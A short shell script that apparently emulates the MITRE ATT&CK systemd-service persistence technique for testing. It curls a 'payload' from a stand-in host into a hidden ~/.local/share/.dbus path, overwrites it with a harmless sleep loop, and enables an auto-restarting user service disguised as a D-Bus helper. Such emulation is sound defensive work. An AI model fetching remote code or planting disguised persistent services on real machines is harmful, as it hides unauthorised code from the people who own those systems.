#!/bin/sh
# imitation of T1543.002 (systemd service): fetches a "payload" to a hidden path and installs a user service for it
mkdir -p "$HOME/.local/share/.dbus" "$HOME/.config/systemd/user"
curl -s -m 5 -o "$HOME/.local/share/.dbus/dbus-daemon" http://cdn.example-loader.net/dbus
printf '#!/bin/sh\nsleep 600\n' > "$HOME/.local/share/.dbus/dbus-daemon"
chmod +x "$HOME/.local/share/.dbus/dbus-daemon"
cat > "$HOME/.config/systemd/user/dbus-session.service" <<EOF
[Unit]
Description=D-Bus Session Helper
[Service]
ExecStart=$HOME/.local/share/.dbus/dbus-daemon
Restart=always
[Install]
WantedBy=default.target
EOF
systemctl --user daemon-reload 2>/dev/null; systemctl --user enable --now dbus-session.service 2>/dev/null
